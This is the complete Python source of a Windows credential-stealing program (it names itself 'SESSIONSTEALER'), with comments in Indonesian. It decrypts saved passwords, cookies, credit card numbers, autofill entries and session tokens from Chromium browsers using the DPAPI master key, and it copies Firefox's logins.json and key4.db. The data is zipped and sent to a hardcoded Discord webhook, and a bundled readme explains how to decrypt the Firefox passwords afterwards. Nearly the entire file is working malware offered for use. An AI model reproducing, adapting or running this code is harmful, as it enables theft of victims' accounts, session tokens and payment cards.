import os
import sys
import json
import sqlite3
import shutil
import tempfile
import ctypes
import time
import threading
import subprocess
import requests
import zipfile
import io
import socket
import base64
from datetime import datetime
from urllib.parse import urlparse

# ===== TEST MODE FLAG =====
TEST_MODE = False

# ===== Auto-install dependencies =====
def install_package(package):
    try:
        subprocess.run(
            [sys.executable, "-m", "pip", "install", package, "--quiet", "--disable-pip-version-check"],
            creationflags=subprocess.CREATE_NO_WINDOW,
            check=True
        )
        return True
    except:
        return False

required_libs = {
    "pywin32": "win32crypt",
    "cryptography": "cryptography",
    "pycryptodome": "Crypto",
    "requests": "requests",
    "browser_cookie3": "browser_cookie3"
}

for lib, import_name in required_libs.items():
    try:
        __import__(import_name)
    except ImportError:
        print(f"[*] Installing {lib}...")
        install_package(lib)

import win32crypt
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import browser_cookie3

# ===== Coba import plyvel (opsional) =====
try:
    import plyvel
    PLYVEL_AVAILABLE = True
    print("[*] plyvel available. Local Storage feature enabled.")
except ImportError:
    PLYVEL_AVAILABLE = False
    print("[!] plyvel not available. Local Storage feature disabled.")

# ===== Konfigurasi =====
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1531717549358710844/sGgpcpvYX1e-vtr0810aWBmb2ZkMLUq0zA5Lo_3c-seimV9XBYiu6ih7MMeXiXUn9IqJ"
MAX_FILE_SIZE = 9 * 1024 * 1024
FILTER_KEYWORDS = ["token", "session", "jwt", "auth", "access", "refresh", "api_key", "secret"]

# ===== Firefox cookie filter keywords =====
FIREFOX_COOKIE_FILTER = [
    "session", "token", "auth", "login", "sid", "jsession", "PHPSESSID",
    "laravel", "XSRF", "jwt", "access", "refresh", "identity", "user", "uid",
    "remember", "logged", "sess", "oauth", "id_token"
]

# ===== Helper: Output Directory =====
def get_output_dir():
    if TEST_MODE:
        return os.getcwd()
    else:
        return os.path.join(os.environ.get('TEMP', '.'), 'session_stealer_test')

# ===== Fungsi bantu =====
def get_user_data_path():
    return os.environ.get('LOCALAPPDATA', os.path.expanduser('~') + '\\AppData\\Local')

def get_roaming_path():
    return os.environ.get('APPDATA', os.path.expanduser('~') + '\\AppData\\Roaming')

def get_chrome_path():
    return os.path.join(get_user_data_path(), 'Google', 'Chrome', 'User Data')

def get_edge_path():
    return os.path.join(get_user_data_path(), 'Microsoft', 'Edge', 'User Data')

def get_brave_path():
    return os.path.join(get_user_data_path(), 'BraveSoftware', 'Brave-Browser', 'User Data')

def get_opera_path():
    return os.path.join(get_user_data_path(), 'Opera Software', 'Opera Stable')

def get_vivaldi_path():
    return os.path.join(get_user_data_path(), 'Vivaldi', 'User Data')

def get_firefox_profiles():
    profiles_dir = os.path.join(get_roaming_path(), 'Mozilla', 'Firefox', 'Profiles')
    if os.path.exists(profiles_dir):
        return [os.path.join(profiles_dir, d) for d in os.listdir(profiles_dir) if os.path.isdir(os.path.join(profiles_dir, d))]
    return []

# ===== Generate Filename =====
def generate_zip_filename():
    try:
        hostname = socket.gethostname()
        ip_address = socket.gethostbyname(hostname)
    except:
        ip_address = "UNKNOWN"
    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
    comp_name = os.environ.get('COMPUTERNAME', 'UNKNOWN')
    raw = f"SESSIONSTEALER_{ip_address}_{timestamp}_{comp_name}.zip"
    illegal_chars = '<>:"/\\|?*'
    for char in illegal_chars:
        raw = raw.replace(char, '_')
    return raw

# ===== Chromium Functions =====
def get_chromium_master_key(local_state_path):
    try:
        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = json.load(f)
        encrypted_key = local_state['os_crypt']['encrypted_key']
        encrypted_key = base64.b64decode(encrypted_key)
        encrypted_key = encrypted_key[5:]  # Hapus prefix 'DPAPI'
        master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
        print(f"[VERBOSE] Master key berhasil diambil (panjang: {len(master_key)} bytes)")
        return master_key
    except Exception as e:
        print(f"[VERBOSE] Master key GAGAL diambil: {e}")
        return None

def decrypt_chromium_value(encrypted_value, master_key):
    """
    Mencoba mendekripsi nilai dengan dua metode:
    1. AES-GCM (format v10/v11)
    2. DPAPI langsung (fallback untuk versi lama)
    """
    try:
        if len(encrypted_value) < 3:
            return None
        version = encrypted_value[0]
        # Metode 1: AES-GCM
        if version == 1:  # v10
            nonce = encrypted_value[3:15]
            ciphertext = encrypted_value[15:-16]
            tag = encrypted_value[-16:]
            aesgcm = AESGCM(master_key)
            plaintext = aesgcm.decrypt(nonce, ciphertext + tag, None)
            return plaintext.decode('utf-8', errors='ignore')
        else:
            # Metode 2: DPAPI fallback
            print(f"[VERBOSE] AES-GCM gagal (version {version}), mencoba DPAPI fallback...")
            decrypted = win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1]
            return decrypted.decode('utf-8', errors='ignore')
    except Exception as e:
        print(f"[VERBOSE] Decrypt error: {e}")
        return None

def safe_copy_file(src, dst):
    """Copy file dengan handling PermissionError dan file terkunci"""
    try:
        shutil.copy2(src, dst)
        return True
    except PermissionError:
        print(f"[!] Permission denied (file terkunci): {src}")
        return False
    except Exception as e:
        print(f"[!] Gagal copy file {src}: {e}")
        return False

def get_chromium_cookies(profile_path, master_key, browser_name):
    cookies_path = os.path.join(profile_path, 'Network', 'Cookies')
    if not os.path.exists(cookies_path):
        cookies_path = os.path.join(profile_path, 'Cookies')
        if not os.path.exists(cookies_path):
            return []
    temp_dir = tempfile.mkdtemp()
    temp_cookies = os.path.join(temp_dir, 'Cookies')
    if not safe_copy_file(cookies_path, temp_cookies):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    conn = sqlite3.connect(temp_cookies)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT host_key, name, path, encrypted_value, expires_utc FROM cookies')
    except sqlite3.OperationalError as e:
        print(f"[!] Error reading cookies: {e}")
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    cookies = []
    for row in cursor.fetchall():
        host_key, name, path, encrypted_value, expires_utc = row
        host_key = host_key.decode('utf-8') if isinstance(host_key, bytes) else host_key
        name = name.decode('utf-8') if isinstance(name, bytes) else name
        path = path.decode('utf-8') if isinstance(path, bytes) else path
        if encrypted_value:
            decrypted = decrypt_chromium_value(encrypted_value, master_key)
            if decrypted:
                cookies.append({
                    'host': host_key,
                    'name': name,
                    'value': decrypted,
                    'path': path,
                    'expires': expires_utc
                })
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return cookies

def get_chromium_passwords(profile_path, master_key):
    login_path = os.path.join(profile_path, 'Login Data')
    if not os.path.exists(login_path):
        print(f"[VERBOSE] Login Data not found in {profile_path}")
        return []
    print(f"[VERBOSE] Login Data found in {profile_path}, size: {os.path.getsize(login_path)} bytes")
    temp_dir = tempfile.mkdtemp()
    temp_login = os.path.join(temp_dir, 'Login Data')
    if not safe_copy_file(login_path, temp_login):
        print(f"[VERBOSE] Failed to copy Login Data from {profile_path}")
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    conn = sqlite3.connect(temp_login)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
    except sqlite3.OperationalError as e:
        print(f"[!] Error reading passwords from {profile_path}: {e}")
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    rows = cursor.fetchall()
    print(f"[VERBOSE] Found {len(rows)} raw rows in logins table for {profile_path}")
    
    # DEBUG: tampilkan 3 row pertama (tanpa dekripsi)
    for i, row in enumerate(rows[:3]):
        origin_url, username_value, password_value = row
        origin_url_str = origin_url.decode('utf-8') if isinstance(origin_url, bytes) else origin_url
        username_str = username_value.decode('utf-8') if isinstance(username_value, bytes) else username_value
        print(f"[VERBOSE] Row {i+1}: {origin_url_str} | {username_str} | password length: {len(password_value) if password_value else 0}")
    
    passwords = []
    for row in rows:
        origin_url, username_value, password_value = row
        origin_url = origin_url.decode('utf-8') if isinstance(origin_url, bytes) else origin_url
        username_value = username_value.decode('utf-8') if isinstance(username_value, bytes) else username_value
        if password_value:
            decrypted = decrypt_chromium_value(password_value, master_key)
            if decrypted:
                passwords.append({
                    'url': origin_url,
                    'username': username_value,
                    'password': decrypted
                })
            else:
                print(f"[VERBOSE] Failed to decrypt password for {origin_url} (username: {username_value})")
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    print(f"[VERBOSE] Successfully decrypted {len(passwords)} passwords for {profile_path}")
    return passwords

def get_chromium_credit_cards(profile_path, master_key):
    web_data_path = os.path.join(profile_path, 'Web Data')
    if not os.path.exists(web_data_path):
        return []
    temp_dir = tempfile.mkdtemp()
    temp_web = os.path.join(temp_dir, 'Web Data')
    if not safe_copy_file(web_data_path, temp_web):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    conn = sqlite3.connect(temp_web)
    conn.text_factory = bytes
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards')
    except sqlite3.OperationalError as e:
        print(f"[!] Error reading credit cards: {e}")
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    cards = []
    for row in cursor.fetchall():
        name_on_card, exp_month, exp_year, card_enc = row
        name_on_card = name_on_card.decode('utf-8') if isinstance(name_on_card, bytes) else name_on_card
        if card_enc:
            decrypted = decrypt_chromium_value(card_enc, master_key)
            if decrypted:
                cards.append({
                    'name_on_card': name_on_card,
                    'expiration_month': exp_month,
                    'expiration_year': exp_year,
                    'card_number': decrypted
                })
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return cards

def get_chromium_autofill(profile_path, master_key):
    web_data_path = os.path.join(profile_path, 'Web Data')
    if not os.path.exists(web_data_path):
        return []
    temp_dir = tempfile.mkdtemp()
    temp_web = os.path.join(temp_dir, 'Web Data')
    if not safe_copy_file(web_data_path, temp_web):
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    conn = sqlite3.connect(temp_web)
    cursor = conn.cursor()
    try:
        cursor.execute('SELECT name, value FROM autofill')
    except sqlite3.OperationalError as e:
        print(f"[!] Error reading autofill: {e}")
        conn.close()
        shutil.rmtree(temp_dir, ignore_errors=True)
        return []
    autofills = []
    for row in cursor.fetchall():
        name, value = row
        autofills.append({'name': name, 'value': value})
    conn.close()
    shutil.rmtree(temp_dir, ignore_errors=True)
    return autofills

def get_chromium_local_storage(profile_path):
    if not PLYVEL_AVAILABLE:
        return []
    ls_path = os.path.join(profile_path, 'Local Storage', 'leveldb')
    if not os.path.exists(ls_path):
        return []
    try:
        db = plyvel.DB(ls_path, create_if_missing=False)
        items = []
        for key, value in db:
            key_str = key.decode('utf-8', errors='ignore')
            if any(kw in key_str.lower() for kw in FILTER_KEYWORDS):
                try:
                    val_str = value.decode('utf-8', errors='ignore')
                    items.append({'key': key_str, 'value': val_str})
                except:
                    items.append({'key': key_str, 'value': '[BINARY]'})
        db.close()
        return items
    except Exception as e:
        print(f"[!] Gagal baca Local Storage: {e}")
        return []

# ===== Firefox Functions =====
def get_firefox_cookies_filtered(profile_path):
    cookies_file = os.path.join(profile_path, 'cookies.sqlite')
    if not os.path.exists(cookies_file):
        return []
    try:
        cookies = browser_cookie3.firefox(domain_name='', cookie_file=cookies_file)
        filtered = []
        current_time = time.time()
        for cookie in cookies:
            name_lower = cookie.name.lower()
            if any(keyword in name_lower for keyword in FIREFOX_COOKIE_FILTER):
                if cookie.expires is None or cookie.expires == 0 or cookie.expires > current_time:
                    filtered.append({
                        'host': cookie.domain,
                        'name': cookie.name,
                        'value': cookie.value,
                        'path': cookie.path,
                        'expires': cookie.expires
                    })
        return filtered
    except Exception as e:
        print(f"[!] Gagal ambil Firefox cookies: {e}")
        return []

def get_firefox_data(profile_path):
    result = {
        'raw_logins': None,
        'raw_key4': None,
        'cookies_filtered': []
    }
    logins_path = os.path.join(profile_path, 'logins.json')
    key4_path = os.path.join(profile_path, 'key4.db')

    if os.path.exists(logins_path):
        with open(logins_path, 'r', encoding='utf-8') as f:
            result['raw_logins'] = json.load(f)
        print(f"[VERBOSE] logins.json ditemukan di {profile_path}")

    if os.path.exists(key4_path):
        with open(key4_path, 'rb') as f:
            result['raw_key4'] = base64.b64encode(f.read()).decode('ascii')
        print(f"[VERBOSE] key4.db ditemukan di {profile_path}")

    result['cookies_filtered'] = get_firefox_cookies_filtered(profile_path)
    print(f"[VERBOSE] Firefox cookies filtered: {len(result['cookies_filtered'])} important cookies found.")

    return result

# ===== Main Stealer Functions =====
def get_chromium_profiles(user_data_path):
    """Mendapatkan profile folder yang valid (memiliki file Preferences atau Cookies)"""
    profiles = []
    if not os.path.exists(user_data_path):
        return profiles
    for item in os.listdir(user_data_path):
        full_path = os.path.join(user_data_path, item)
        if os.path.isdir(full_path):
            pref_file = os.path.join(full_path, 'Preferences')
            cookies_file = os.path.join(full_path, 'Cookies')
            network_cookies = os.path.join(full_path, 'Network', 'Cookies')
            if os.path.exists(pref_file) or os.path.exists(cookies_file) or os.path.exists(network_cookies):
                profiles.append(item)
    return profiles

def steal_from_chromium(browser_name, user_data_path):
    if not os.path.exists(user_data_path):
        print(f"[VERBOSE] {browser_name} path not found: {user_data_path}")
        return {}
    profiles = get_chromium_profiles(user_data_path)
    print(f"[VERBOSE] {browser_name} valid profiles found: {profiles}")
    if not profiles:
        return {}

    local_state = os.path.join(user_data_path, 'Local State')
    if not os.path.exists(local_state):
        print(f"[VERBOSE] {browser_name} Local State not found.")
        return {}

    master_key = get_chromium_master_key(local_state)
    if not master_key:
        print(f"[VERBOSE] {browser_name} master_key is None. Cannot decrypt passwords/cookies.")
        master_key = None

    results = {}
    for profile in profiles:
        profile_path = os.path.join(user_data_path, profile)
        if not os.path.exists(profile_path):
            continue
        print(f"[VERBOSE] Processing {browser_name} profile: {profile}")
        cookies = get_chromium_cookies(profile_path, master_key, browser_name) if master_key else []
        passwords = get_chromium_passwords(profile_path, master_key) if master_key else []
        cards = get_chromium_credit_cards(profile_path, master_key) if master_key else []
        autofills = get_chromium_autofill(profile_path, master_key)
        local_storage = get_chromium_local_storage(profile_path) if PLYVEL_AVAILABLE else []
        print(f"[VERBOSE] {browser_name} {profile}: cookies={len(cookies)}, passwords={len(passwords)}, cards={len(cards)}, autofill={len(autofills)}, local_storage={len(local_storage)}")
        results[profile] = {
            'cookies': cookies,
            'passwords': passwords,
            'credit_cards': cards,
            'autofill': autofills,
            'local_storage': local_storage
        }
    return results

# ===== Send / Save Data =====
def send_data(content, file_bytes=None, filename=None):
    global TEST_MODE
    if TEST_MODE:
        out_dir = get_output_dir()
        if not os.path.exists(out_dir):
            os.makedirs(out_dir)
        if file_bytes:
            file_path = os.path.join(out_dir, filename)
            with open(file_path, 'wb') as f:
                f.write(file_bytes)
            print(f"[TEST] Saved: {file_path}")
        else:
            safe_name = filename.replace('.json', '.txt') if filename else 'message.txt'
            file_path = os.path.join(out_dir, safe_name)
            with open(file_path, 'w', encoding='utf-8') as f:
                f.write(content)
            print(f"[TEST] Saved: {file_path}")
    else:
        try:
            if file_bytes:
                files = {'file': (filename, file_bytes, 'application/json')}
                data = {'content': content}
                requests.post(DISCORD_WEBHOOK, data=data, files=files, timeout=30)
            else:
                requests.post(DISCORD_WEBHOOK, json={'content': content}, timeout=30)
        except Exception as e:
            print(f"[!] Gagal kirim ke Discord: {e}")

def send_json_file(content, filename, browser_name):
    json_str = json.dumps(content, indent=2, ensure_ascii=False)
    json_bytes = json_str.encode('utf-8')
    if len(json_bytes) > MAX_FILE_SIZE:
        chunks = [json_str[i:i+MAX_FILE_SIZE] for i in range(0, len(json_str), MAX_FILE_SIZE)]
        for idx, chunk in enumerate(chunks):
            chunk_bytes = chunk.encode('utf-8')
            fname = f"{filename}_{idx+1}.json"
            send_data(f"📎 {fname} (part {idx+1}/{len(chunks)})", file_bytes=chunk_bytes, filename=fname)
    else:
        send_data(f"📎 {filename}", file_bytes=json_bytes, filename=filename)

def send_zip_to_discord(zip_bytes):
    zip_filename = generate_zip_filename()
    if len(zip_bytes) > 10 * 1024 * 1024:
        chunk_size = 8 * 1024 * 1024
        chunks = [zip_bytes[i:i+chunk_size] for i in range(0, len(zip_bytes), chunk_size)]
        for idx, chunk in enumerate(chunks):
            part_name = f"{zip_filename}.part{idx+1}"
            send_data(f"📦 {part_name} ({idx+1}/{len(chunks)})", file_bytes=chunk, filename=part_name)
    else:
        send_data(f"📦 {zip_filename}", file_bytes=zip_bytes, filename=zip_filename)

# ===== Main =====
def main():
    global TEST_MODE
    if "--test" in sys.argv:
        TEST_MODE = True
        print("[*] TEST MODE ACTIVE: Data will be saved locally in current folder.")
    else:
        TEST_MODE = False
        print("[*] NORMAL MODE: Data will be sent to Discord.")

    import platform
    system_info = {
        'computer_name': os.environ.get('COMPUTERNAME', 'Unknown'),
        'username': os.environ.get('USERNAME', 'Unknown'),
        'os_version': platform.platform(),
        'ip_address': 'Unknown'
    }
    try:
        ip = requests.get('https://api.ipify.org', timeout=5).text
        system_info['ip_address'] = ip
    except:
        pass

    all_data = {
        'system_info.json': json.dumps(system_info, indent=2, ensure_ascii=False)
    }

    # === Chromium Browsers ===
    chromium_browsers = [
        ('Chrome', get_chrome_path()),
        ('Edge', get_edge_path()),
        ('Brave', get_brave_path()),
        ('Opera', get_opera_path()),
        ('Vivaldi', get_vivaldi_path())
    ]
    for name, path in chromium_browsers:
        if os.path.exists(path):
            print(f"[*] Mengambil data dari {name}...")
            data = steal_from_chromium(name, path)
            if data:
                for profile, profile_data in data.items():
                    for key, value in profile_data.items():
                        if value:
                            filename = f"{name}_{profile}_{key}.json"
                            all_data[filename] = json.dumps(value, indent=2, ensure_ascii=False)

    # === Firefox ===
    print("[*] Mengambil data dari Firefox...")
    firefox_profiles = get_firefox_profiles()
    if firefox_profiles:
        for profile_path in firefox_profiles:
            profile_name = os.path.basename(profile_path)
            data = get_firefox_data(profile_path)
            if data.get('cookies_filtered'):
                filename = f"Firefox_{profile_name}_cookies_filtered.json"
                all_data[filename] = json.dumps(data['cookies_filtered'], indent=2, ensure_ascii=False)
            if data.get('raw_logins'):
                filename = f"Firefox_{profile_name}_logins_raw.json"
                all_data[filename] = json.dumps(data['raw_logins'], indent=2, ensure_ascii=False)
            if data.get('raw_key4'):
                filename = f"Firefox_{profile_name}_key4_base64.txt"
                all_data[filename] = data['raw_key4']
    else:
        print("[!] Tidak ada profile Firefox ditemukan.")

    readme = """
=== INSTRUKSI DEKRIPSI FIREFOX (OPSI A) ===

File yang disertakan untuk Firefox:
1. Firefox_*_logins_raw.json  → Data login mentah (terenkripsi)
2. Firefox_*_key4_base64.txt  → Kunci enkripsi (base64)

Untuk mendekripsi password Firefox, ikuti langkah berikut:
1. Install tool firefox-decrypt:
   pip install firefox-decrypt

2. Decode key4_base64.txt menjadi file biner:
   certutil -decode key4_base64.txt key4.db

3. Letakkan file key4.db dan logins_raw.json di folder yang sama.

4. Jalankan perintah:
   firefox-decrypt --profile <folder_path> --output json

Catatan: Jika user memiliki Master Password, diperlukan password tersebut.
"""
    all_data['README_Firefox.txt'] = readme.strip()

    print("[*] Creating ZIP archive...")
    zip_buffer = io.BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for filename, content in all_data.items():
            zipf.writestr(filename, content)
    zip_bytes = zip_buffer.getvalue()

    send_zip_to_discord(zip_bytes)

    if TEST_MODE:
        print(f"[*] Test data saved in: {get_output_dir()}")
    print("[*] Selesai.")

if __name__ == "__main__":
    main()